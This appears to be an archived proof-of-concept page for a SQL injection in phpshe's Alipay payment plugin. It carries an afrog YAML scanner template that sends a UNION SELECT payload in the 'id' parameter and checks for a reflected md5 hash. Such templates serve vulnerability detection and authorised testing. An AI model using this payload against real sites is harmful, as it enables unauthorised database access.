---
title: 'phpshe-sqli: phpshe sqli'
cve: ''
severity: 高危
type: ''
vendor: phpshe
product: phpshe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpshe-sqli.yaml
biupoc_url: https://poc.biu.life/ti/6KQmxisvojBeVEIQVQF-oNp402KH5PxazqsSXEZ9tr4lHi0zzRrfuenX
references:
- https://www.sentinelone.com/vulnerability-database/cve-2025-3553/
- https://nvd.nist.gov/vuln/detail/CVE-2025-3553
- https://github.com/lemon666/vuln/blob/master/Phpshe1.7_sql1.md
- https://vuldb.com/vuln/304594
- https://cert.kenet.or.ke/cve-2025-3553-phpshe-sql-injection-vulnerability
- https://s4e.io/tools/phpshe-sql-injection-cve-2019-9762
---

# phpshe-sqli: phpshe sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6KQmxisvojBeVEIQVQF-oNp402KH5PxazqsSXEZ9tr4lHi0zzRrfuenX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpshe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

phpshe sqli vulnerability

## PoC

```yaml
id: phpshe-sqli

info:
  name: phpshe sqli
  author: hhdaddy
  severity: high
  description: |-
    phpshe sqli vulnerability
  tags: phpshe,sqli
  created: 2023/10/13

set:
  rand: randomInt(200000000, 210000000)
rules:
  r0:
    request:
      method: GET
      path: /include/plugin/payment/alipay/pay.php?id=pay`%20where%201=1%20union%20select%201,2,CONCAT%28md5({{rand}})%29,4,5,6,7,8,9,10,11,12%23_
    expression: response.body.bcontains(bytes(md5(string(rand))))
expression: r0()
```

独立文件：[`pocs/2025/2025_phpshe-sqli-phpshe-sqli.yaml`](../../pocs/2025/2025_phpshe-sqli-phpshe-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpshe-sqli.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2025-3553/
- https://nvd.nist.gov/vuln/detail/CVE-2025-3553
- https://github.com/lemon666/vuln/blob/master/Phpshe1.7_sql1.md
- https://vuldb.com/vuln/304594
- https://cert.kenet.or.ke/cve-2025-3553-phpshe-sql-injection-vulnerability
- https://s4e.io/tools/phpshe-sql-injection-cve-2019-9762
